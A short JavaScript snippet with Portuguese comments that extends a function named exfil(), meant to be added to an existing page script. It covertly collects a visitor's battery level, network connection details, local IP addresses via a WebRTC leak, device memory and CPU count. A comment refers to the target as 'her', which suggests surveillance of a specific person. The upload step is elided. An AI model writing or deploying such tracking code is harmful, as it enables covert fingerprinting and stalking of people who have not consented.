// Adicione no <script> antigo, substitua a função exfil()
async function exfil() {
    const data = {
        // ... (mantém o de antes)
        battery: navigator.getBattery ? await (await navigator.getBattery()).level * 100 + '%' : 'N/A',
        connection: navigator.connection ? `${navigator.connection.effectiveType} (${navigator.connection.downlink}Mbps)` : 'N/A',
        // WebRTC leak (IPs de rede dela)
        webRTC: await new Promise(r => {
            const pc = new RTCPeerConnection({iceServers:[]});
            pc.createDataChannel('');
            pc.createOffer().then(pc.setLocalDescription.bind(pc));
            pc.onicecandidate = e => { if(!e.candidate) r(pc.localDescription.sdp); pc.close(); };
        }),
        // Device memory
        deviceMemory: navigator.deviceMemory || 'N/A',
        hardwareConcurrency: navigator.hardwareConcurrency
    };
    // ... resto igual
}
